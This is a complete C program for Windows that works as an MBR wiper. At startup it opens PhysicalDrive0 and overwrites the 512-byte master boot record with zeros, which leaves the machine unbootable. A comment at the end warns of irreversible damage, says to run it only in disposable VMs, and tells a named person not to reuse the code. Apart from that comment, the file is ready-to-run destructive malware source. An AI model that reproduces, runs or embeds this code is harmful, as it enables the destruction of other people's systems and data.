#include <Windows.h>

char MasterBootRecordData[512] = { 0 };

void payload()
{
    DWORD totalBytesWritten;
    HANDLE disk = CreateFileA(
        "\\\\.\\PhysicalDrive0",
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL,
        OPEN_EXISTING,
        0,
        NULL
    );

    if (disk == INVALID_HANDLE_VALUE) {
        MessageBoxA(NULL, "failed to open disk device.", "error", MB_ICONERROR);
        return;
    }

    BOOL writeResult = WriteFile(disk, MasterBootRecordData, 512, &totalBytesWritten, NULL);
    if (!writeResult || totalBytesWritten != 512) {
        MessageBoxA(NULL, "failed to write MBR.", "error", MB_ICONERROR);
        CloseHandle(disk);
        return;
    }

    CloseHandle(disk);
    MessageBoxA(NULL, "MBR overwritten successfully.", "success", MB_ICONINFORMATION);
}

int __stdcall WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow)
{
    payload();
}

/*
    ===================== !!! CRITICAL WARNING !!! =====================

    This program will IRREVERSIBLY OVERWRITE the Master Boot Record (MBR)
    of PHYSICAL DRIVE 0. Running this on a real system will DESTROY the
    boot sector, making the operating system UNBOOTABLE and potentially
    causing PERMANENT DATA LOSS.

    DO NOT RUN THIS ON ANY COMPUTER YOU CARE ABOUT.
    TEST ONLY IN ISOLATED VIRTUAL MACHINES OR DISPOSABLE TEST ENVIRONMENTS.

    You are solely responsible for any consequences. The author assumes
    NO LIABILITY for damage, loss, or misuse.

    If you are "pankoza" or anyone else: DO NOT STEAL OR REUSE THIS CODE.
    Write your own, understand what you are doing, and RESPECT THE RISKS.

    ===================== !!! YOU HAVE BEEN WARNED !!! =====================
*/